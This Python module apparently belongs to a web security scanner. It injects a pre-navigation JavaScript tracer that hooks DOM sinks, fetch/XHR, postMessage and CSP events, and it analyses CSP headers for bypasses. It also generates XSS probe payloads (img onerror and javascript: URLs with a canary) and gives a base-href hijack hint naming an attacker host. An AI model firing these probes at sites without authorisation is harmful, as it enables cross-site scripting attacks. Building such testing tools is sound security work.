"""Pre-navigation Chrome DevTools Protocol (CDP) & Playwright DOM tracer helpers.

Provides an init script injected via Page.addScriptToEvaluateOnNewDocument /
context.add_init_script() so DOM sinks, CSPT fetch/XHR requests, CSP violations,
and postMessage listener registrations are captured from the very first instruction
of page load — avoiding the blind spot of post-load eval instrumentation.
"""

from __future__ import annotations

import re
from typing import Any


PRE_NAV_INIT_SCRIPT = r"""
(() => {
  if (window.__metis_dom_tracer_installed) return;
  window.__metis_dom_tracer_installed = true;

  const MAX_ITEMS = 250;
  const trace = {
    sinks: [],
    cspt_requests: [],
    postmessage_listeners: [],
    postmessage_accesses: [],
    xss_captured: [],
    csp_violations: [],
  };
  window.__metis_dom_trace = trace;

  function shortStack() {
    try {
      const err = new Error();
      return String(err.stack || "")
        .split("\n")
        .slice(2, 7)
        .map((s) => s.trim())
        .join(" | ");
    } catch {
      return "";
    }
  }

  function safeStr(val, limit = 400) {
    try {
      if (val === undefined) return "undefined";
      if (val === null) return "null";
      if (typeof val === "string") return val.slice(0, limit);
      return JSON.stringify(val).slice(0, limit);
    } catch {
      try {
        return String(val).slice(0, limit);
      } catch {
        return "[unserializable]";
      }
    }
  }

  function pushTrace(bucket, entry) {
    try {
      if (trace[bucket].length < MAX_ITEMS) {
        trace[bucket].push({
          ...entry,
          url: location.href,
          ts: Date.now(),
        });
      }
    } catch {}
  }

  function getActiveSources() {
    const sources = [];
    try {
      if (window.__METIS_CANARY) {
        sources.push({ name: "canary", value: String(window.__METIS_CANARY) });
      }
      if (location.search && location.search.length > 1) {
        const sp = new URLSearchParams(location.search);
        for (const [k, v] of sp.entries()) {
          if (v && v.length >= 3) {
            sources.push({ name: `query:${k}`, value: v });
          }
        }
      }
      if (location.hash && location.hash.length > 2) {
        sources.push({ name: "location.hash", value: decodeURIComponent(location.hash.slice(1)) });
      }
      if (location.pathname && location.pathname.length > 1) {
        for (const seg of location.pathname.split("/").filter((s) => s.length >= 4)) {
          sources.push({ name: "location.pathname", value: decodeURIComponent(seg) });
        }
      }
      if (window.name && window.name.length >= 3) {
        sources.push({ name: "window.name", value: window.name });
      }
    } catch {}
    return sources;
  }

  function checkTaintedSources(strVal) {
    const matched = [];
    if (!strVal) return matched;
    const text = String(strVal);
    for (const src of getActiveSources()) {
      if (src.value && text.includes(src.value)) {
        matched.push(src.name);
      }
    }
    return matched;
  }

  function recordSink(sinkName, val, extra = {}) {
    const strVal = safeStr(val, 500);
    const taintedBy = checkTaintedSources(strVal);
    pushTrace("sinks", {
      sink: sinkName,
      value: strVal,
      tainted_by: taintedBy,
      stack: shortStack(),
      ...extra,
    });
  }

  // 1. Property setter sinks (innerHTML, outerHTML, script.src, iframe.srcdoc)
  function wrapDescriptorSetter(proto, prop, sinkName) {
    try {
      const desc = Object.getOwnPropertyDescriptor(proto, prop);
      if (!desc || !desc.set || !desc.configurable) return;
      Object.defineProperty(proto, prop, {
        configurable: true,
        enumerable: desc.enumerable,
        get: desc.get,
        set(value) {
          recordSink(sinkName, value);
          return desc.set.call(this, value);
        },
      });
    } catch {}
  }

  wrapDescriptorSetter(Element.prototype, "innerHTML", "Element.innerHTML");
  wrapDescriptorSetter(Element.prototype, "outerHTML", "Element.outerHTML");
  wrapDescriptorSetter(HTMLScriptElement.prototype, "src", "HTMLScriptElement.src");
  wrapDescriptorSetter(HTMLIFrameElement.prototype, "srcdoc", "HTMLIFrameElement.srcdoc");

  // 2. Method sinks
  function wrapMethod(proto, methodName, sinkName, argExtractor) {
    try {
      const orig = proto[methodName];
      if (typeof orig !== "function") return;
      proto[methodName] = function (...args) {
        try {
          recordSink(sinkName, argExtractor ? argExtractor(args) : args[0]);
        } catch {}
        return orig.apply(this, args);
      };
    } catch {}
  }

  wrapMethod(Element.prototype, "insertAdjacentHTML", "Element.insertAdjacentHTML", (a) => a[1]);
  wrapMethod(Element.prototype, "setHTMLUnsafe", "Element.setHTMLUnsafe", (a) => a[0]);
  wrapMethod(Document.prototype, "write", "document.write", (a) => a.join(""));
  wrapMethod(Document.prototype, "writeln", "document.writeln", (a) => a.join(""));
  wrapMethod(Range.prototype, "createContextualFragment", "Range.createContextualFragment", (a) => a[0]);
  wrapMethod(DOMParser.prototype, "parseFromString", "DOMParser.parseFromString", (a) => a[0]);

  try {
    const origEval = window.eval;
    window.eval = function (code) {
      recordSink("eval", code);
      return origEval.call(window, code);
    };
  } catch {}

  try {
    const OrigFunction = window.Function;
    const WrappedFunction = function (...args) {
      recordSink("Function", args.join(", "));
      return OrigFunction.apply(this, args);
    };
    WrappedFunction.prototype = OrigFunction.prototype;
    window.Function = WrappedFunction;
  } catch {}

  try {
    const origSetTimeout = window.setTimeout;
    window.setTimeout = function (handler, ...rest) {
      if (typeof handler === "string") {
        recordSink("setTimeout(string)", handler);
      }
      return origSetTimeout.call(this, handler, ...rest);
    };
    const origSetInterval = window.setInterval;
    window.setInterval = function (handler, ...rest) {
      if (typeof handler === "string") {
        recordSink("setInterval(string)", handler);
      }
      return origSetInterval.call(this, handler, ...rest);
    };
  } catch {}

  // 3. CSPT request tracking (fetch + XMLHttpRequest)
  function checkCspt(apiName, rawUrl) {
    try {
      const urlStr = String(rawUrl || "");
      const taintedBy = checkTaintedSources(urlStr);
      const hasTraversal =
        urlStr.includes("../") ||
        urlStr.toLowerCase().includes("%2e%2e") ||
        taintedBy.length > 0;
      if (hasTraversal) {
        pushTrace("cspt_requests", {
          api: apiName,
          target_url: urlStr.slice(0, 500),
          matched_sources: taintedBy,
          has_dot_dot_slash: urlStr.includes("../") || urlStr.toLowerCase().includes("%2e%2e"),
          stack: shortStack(),
        });
      }
    } catch {}
  }

  try {
    const origFetch = window.fetch;
    window.fetch = function (input, init) {
      const reqUrl = typeof input === "string" ? input : (input && input.url) || "";
      checkCspt("fetch", reqUrl);
      return origFetch.apply(this, arguments);
    };
  } catch {}

  try {
    const origXhrOpen = XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open = function (method, url) {
      checkCspt(`XHR.${String(method || "GET")}`, url);
      return origXhrOpen.apply(this, arguments);
    };
  } catch {}

  // 4. postMessage listener hook (captures boot-time registrations)
  try {
    const origAddEventListener = EventTarget.prototype.addEventListener;
    EventTarget.prototype.addEventListener = function (type, listener, options) {
      if (type === "message" && listener) {
        let src = "";
        try {
          src = typeof listener === "function" ? listener.toString().slice(0, 1500) : String(listener);
        } catch {}
        pushTrace("postmessage_listeners", {
          kind: "addEventListener",
          target: this === window ? "window" : (this && this.constructor && this.constructor.name) || "EventTarget",
          listener_source: src,
          stack: shortStack(),
        });
      }
      return origAddEventListener.call(this, type, listener, options);
    };
  } catch {}

  // 5. Proxy trap dispatcher for dynamic postMessage property discovery
  window.__metis_dispatch_traced_postmessage = function (payload, originVal = window.location.origin) {
    const accesses = [];
    function wrapProxy(obj, pathPrefix) {
      if (!obj || typeof obj !== "object") return obj;
      return new Proxy(obj, {
        get(target, prop, receiver) {
          if (typeof prop === "symbol") return Reflect.get(target, prop, receiver);
          const fullPath = pathPrefix ? `${pathPrefix}.${String(prop)}` : String(prop);
          accesses.push(fullPath);
          pushTrace("postmessage_accesses", { path: fullPath });
          const val = Reflect.get(target, prop, receiver);
          if (val && typeof val === "object") {
            return wrapProxy(val, fullPath);
          }
          return val;
        },
        has(target, prop) {
          const fullPath = pathPrefix ? `${pathPrefix}.${String(prop)}` : String(prop);
          accesses.push(fullPath);
          pushTrace("postmessage_accesses", { path: fullPath });
          return Reflect.has(target, prop);
        },
      });
    }

    const proxied = typeof payload === "object" && payload !== null ? wrapProxy(payload, "data") : payload;
    try {
      const ev = new MessageEvent("message", {
        data: proxied,
        origin: originVal,
        source: window,
      });
      window.dispatchEvent(ev);
    } catch {}
    return [...new Set(accesses)];
  };

  // 6. Non-blocking execution / CSP violation hooks
  for (const fnName of ["alert", "confirm", "prompt"]) {
    try {
      const orig = window[fnName];
      window[fnName] = function (msg) {
        pushTrace("xss_captured", { fn: fnName, arg: safeStr(msg, 300), stack: shortStack() });
        if (fnName === "confirm") return false;
        if (fnName === "prompt") return null;
        return undefined;
      };
      window[fnName].__metis_orig = orig;
    } catch {}
  }

  try {
    document.addEventListener("securitypolicyviolation", (e) => {
      pushTrace("csp_violations", {
        blockedURI: e.blockedURI,
        violatedDirective: e.violatedDirective,
        effectiveDirective: e.effectiveDirective,
        sourceFile: e.sourceFile,
        lineNumber: e.lineNumber,
      });
    });
  } catch {}
})();
"""


def analyze_csp_header(csp_value: str) -> dict[str, Any]:
    """Parse a Content-Security-Policy header and identify 2026 bypass vectors."""
    raw = (csp_value or "").strip()
    if not raw:
        return {
            "present": False,
            "directives": {},
            "weaknesses": ["no_csp_header"],
            "bypass_hints": ["No Content-Security-Policy header; standard inline script execution is unrestricted."],
        }

    directives: dict[str, list[str]] = {}
    for part in raw.split(";"):
        tokens = part.strip().split()
        if not tokens:
            continue
        name = tokens[0].lower()
        directives[name] = tokens[1:]

    script_src = directives.get("script-src") or directives.get("default-src") or []
    weaknesses: list[str] = []
    hints: list[str] = []

    has_nonce_or_hash = any(
        tok.startswith(("'nonce-", "'sha256-", "'sha384-", "'sha512-"))
        for tok in script_src
    )

    if "'unsafe-inline'" in script_src and not has_nonce_or_hash:
        weaknesses.append("unsafe_inline_script")
        hints.append("'unsafe-inline' allows direct inline script and event-handler XSS.")

    if "'unsafe-eval'" in script_src:
        weaknesses.append("unsafe_eval_present")
        hints.append("'unsafe-eval' permits Angular/Vue/template compiler gadgets and eval()-based sinks.")

    if "'strict-dynamic'" in script_src:
        weaknesses.append("strict_dynamic_gadget_surface")
        hints.append(
            "'strict-dynamic' ignores allowlists once a trusted script loads; probe DOM Clobbering of Webpack/Vite document.currentScript or script gadgets."
        )

    if "base-uri" not in directives and ("'strict-dynamic'" in script_src or has_nonce_or_hash):
        weaknesses.append("missing_base_uri")
        hints.append(
            "Missing base-uri directive alongside nonces/strict-dynamic: injecting <base href='https://attacker.tld/'> hijacks relative script and module imports."
        )

    cdn_markers = (
        "*",
        "https:",
        "http:",
        "data:",
        "blob:",
        "jsdelivr",
        "unpkg",
        "cdnjs",
        "googleapis",
        "gstatic",
        "cloudfront",
        "amazonaws",
        "googletagmanager",
    )
    matched_cdns = [
        tok for tok in script_src if any(marker in tok.lower() for marker in cdn_markers)
    ]
    if matched_cdns:
        weaknesses.append("wildcard_or_cdn_allowlist")
        hints.append(
            f"Permissive script-src allowlist entries ({', '.join(matched_cdns[:5])}) may expose JSONP endpoints, Angular/Vue CDN gadgets, or importmap hijacking."
        )

    if "require-trusted-types-for" not in directives:
        weaknesses.append("missing_trusted_types")

    if "frame-ancestors" not in directives:
        weaknesses.append("missing_frame_ancestors")

    if "'self'" in script_src and ("'unsafe-inline'" in script_src or not has_nonce_or_hash):
        weaknesses.append("importmap_or_same_origin_upload_surface")

    return {
        "present": True,
        "directives": directives,
        "weaknesses": weaknesses,
        "bypass_hints": hints,
    }


def build_postmessage_probe_payloads(
    observed_paths: list[str] | None = None,
    canary: str = "metis7x",
) -> list[Any]:
    """Generate smart postMessage probe payloads tailored to observed Proxy accesses."""
    xss_snippet = f"<img src=x id={canary} onerror=window.__metis_pm_xss='{canary}'>"
    payloads: list[Any] = [
        canary,
        xss_snippet,
        f"javascript:window.__metis_pm_xss='{canary}'",
    ]

    nested_probe: dict[str, Any] = {
        "type": canary,
        "action": canary,
        "event": canary,
        "url": f"https://{canary}.example.invalid/",
        "redirectUrl": f"javascript:window.__metis_pm_xss='{canary}'",
        "html": xss_snippet,
        "content": xss_snippet,
        "message": xss_snippet,
        "data": xss_snippet,
    }

    for path in observed_paths or []:
        parts = [p for p in re.split(r"\.", path) if p and p != "data"]
        if not parts:
            continue
        cursor = nested_probe
        for part in parts[:-1]:
            if part not in cursor or not isinstance(cursor[part], dict):
                cursor[part] = {}
            cursor = cursor[part]
        leaf = parts[-1]
        if leaf not in cursor:
            cursor[leaf] = xss_snippet if any(k in leaf.lower() for k in ("html", "msg", "text", "body", "content")) else canary

    payloads.append(nested_probe)
    return payloads
